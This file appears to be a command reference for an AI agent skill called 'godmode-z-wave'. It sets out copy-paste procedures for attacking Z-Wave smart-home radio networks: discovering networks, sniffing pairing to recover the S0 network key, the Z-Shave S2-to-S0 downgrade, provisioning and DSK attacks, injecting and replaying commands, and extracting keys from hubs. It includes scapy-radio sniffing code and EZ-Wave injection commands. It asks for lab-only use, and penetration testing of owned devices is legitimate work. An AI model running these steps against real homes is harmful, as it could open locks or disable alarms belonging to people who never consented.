# Z-Wave Command Arsenal — `godmode-z-wave`

Exhaustive, copy-paste set for sub-GHz Z-Wave capture, inclusion observation, S0 key recovery, Z-Shave S2→S0 downgrade, S2/DSK analysis, and unauthenticated-command injection/replay. Authorized/owned-lab targets only; **never operate a production lock/alarm** — toggle a benign lab device for actuation PoC. `SKILL.md` holds the curated subset and the S0/Z-Shave theory — this file is the long tail. Region/frequency must match the target or you capture nothing.

Legend: `<HomeID>` = 4-byte controller network ID, `<NodeID>` = device node, EU 868.42 MHz / US 908.42 MHz / LR 912/920 MHz.

---

## 0. Hardware → capability map

| Tool | Radio | Captures | Decodes S2 | Injects |
|---|---|---|---|---|
| **Silicon Labs Zniffer** | UZB7 / 500-/700-series stick in **Zniffer firmware** | ✓ most reliable; shows security class per frame | **✓** (with network key + SPAN sync) | ✗ (capture only) |
| **EZ-Wave** | TI CC1110-class / supported SDR | ✓ survey + enum | partial | **✓** (eztransmit) |
| **scapy-radio** | HackRF / RTL-SDR / BladeRF + GNU Radio | ✓ (Z-Wave flowgraph) | manual | ✓ (scapy craft) |
| **YARD Stick One** | CC1111 sub-GHz | ✓ raw FSK | manual | ✓ |
| **Z-Wave JS** (zwave-js-ui) | 500/700/800 UZB controller | controller-level packet log + node dump | ✓ (holds keys as controller) | ✓ (as controller) |

Z-Wave uses FSK/GFSK at 9.6 / 40 / 100 kbps (and LR). **Zniffer v4.65+** supports Z-Wave Long Range. 800-series parts (ZG23/ZGM230S) store keys in **SecureVault High** — RF/key extraction is resisted at the device.

## 1. Region / frequency (set FIRST)

```bash
# EU 868.42 MHz | US 908.42 MHz | ANZ/HK 919.8 | LR US 912/920 MHz
# a region mismatch = zero capture. Confirm the device's region from its label/FCC ID.
# For SDR, tune the flowgraph/center freq to the region before anything else.
```

## 2. Capture & survey

```bash
# EZ-Wave: discover networks + enumerate nodes/command classes
ezstumbler                               # discover Z-Wave Home IDs / networks in range
ezrecon -d <HomeID>                      # enumerate nodes + supported command classes
ezrecon -d <HomeID> --unsecure           # which command classes are accepted UNENCRYPTED (high value)

# scapy-radio: run the Z-Wave GNU Radio flowgraph, then sniff in Scapy (Python2 tooling)
python2 - <<'PY'
from scapy.all import *
load_module("gnuradio")
# switch_radio_protocol("Zwave")
pkts = sniff(radio="Zwave", count=100)
pkts.summary()                            # Home ID, Node ID, command class per frame
wrpcap("zwave.pcap", pkts)
PY

# Zniffer (most reliable): run the Silicon Labs Zniffer app with a UZB in Zniffer firmware.
# It shows security class (none / S0 / S2) per frame — the definitive way to confirm S0 vs S2.
```

## 3. Observe inclusion & recover the S0 key

The network key is only sent at **inclusion (pairing)** — you must catch that moment.

```bash
# 1. capture during (re)inclusion (power-cycle the device, or trigger re-include)
#    scapy-radio sniff -> join.pcap, or Zniffer capture
# 2. S0: the controller sends the real network key encrypted under a TEMPORARY key that is
#    AES-ECB(all-zero-key, nonce material) -> derivable from a known constant -> decrypt key-set.
# 3. recover the network key -> decrypt all S0 traffic + forge valid S0 commands.
# EZ-Wave / community tooling implements the S0 temp-key derivation; Zniffer can decrypt once
# you supply the recovered network key.
```

## 4. Z-Shave — S2 → S0 downgrade (Pen Test Partners, 2018)

```bash
# Force an S2-capable device/controller to include over S0, then recover the weak S0 key.
# Approach: present as a NON-S2 controller / suppress the S2 bootstrapping during inclusion;
# an uncertified or misconfigured controller silently downgrades without a user-visible warning.
# TEST: attempt inclusion while denying S2 and watch (Zniffer security-class column) whether
#       the device completes over S0 without a hard failure / without surfacing a warning.
```

## 5. S2 / DSK analysis (when S2 is actually enforced)

```bash
# The S2 crypto (ECDH Curve25519 + AES-CCM, per-frame nonce + sequence) is strong — attack
# the PROVISIONING, not the math:
#  - obtain the DSK (Device Specific Key): read the label/QR, or sniff it from the hub's
#    companion app / provisioning backup / SmartStart QR list.
#  - open inclusion windows: if the controller is left including, add a rogue node.
#  - implementation bugs: Z/IP gateway + hub firmware, S2 nonce handling -> fuzz + check advisories.
# Zniffer S2 decryption REQUIRES the network key AND SPAN synchronization (capture from inclusion).
```

## 6. Inject / replay unauthenticated command classes

```bash
# EZ-Wave: send a command to a node (toggle a BENIGN lab switch — never a production lock)
eztransmit -d <HomeID> -n <NodeID> --class BINARY_SWITCH --value on
eztransmit -d <HomeID> -n <NodeID> --class BINARY_SWITCH --value off

# replay a captured command frame (S0 had weak per-frame replay protection in some impls)
#   capture -> resend; S2 adds nonce/sequence so replay should FAIL (that's the test)

# once you hold the S0 network key, FORGE valid commands outright (lab only)
```

## 7. Z-Wave JS / hub pivot (often the softest path to keys)

```bash
# The controller/hub (SmartThings, Vera, Home Assistant + Z-Wave JS stick, Z/IP gateway)
# STORES the network key and bridges Z-Wave to IP. Compromising it yields keys + full mesh
# control with no RF work.
# Z-Wave JS: inspect node dump / keys in zwave-js-ui (if you have hub access)
#   cache/config holds S0/S2 keys; the driver logs decrypted traffic at loglevel debug.
# cross-check RF-recovered keys against a hub backup.
```

---

## Tool index

- EZ-Wave — https://github.com/AFITWiSec/EZ-Wave
- scapy-radio — https://github.com/BastilleResearch/scapy-radio
- Silicon Labs Zniffer / Z-Wave — https://www.silabs.com/wireless/z-wave ; "Decrypt Z-Wave RF frames using the Zniffer" — https://www.silabs.com/documents/public/training/wireless/decrypt-z-wave-rf-frames-using-the-zniffer.pdf
- Z-Wave JS (node-zwave-js / zwave-js-ui) — https://github.com/zwave-js/node-zwave-js
- Z-Shave — https://www.pentestpartners.com/security-blog/z-shave-exploiting-z-wave-downgrade-attacks/
- Z-Force / Security Evaluation of Z-Wave — https://sensepost.com/blog/2013/z-wave-security/
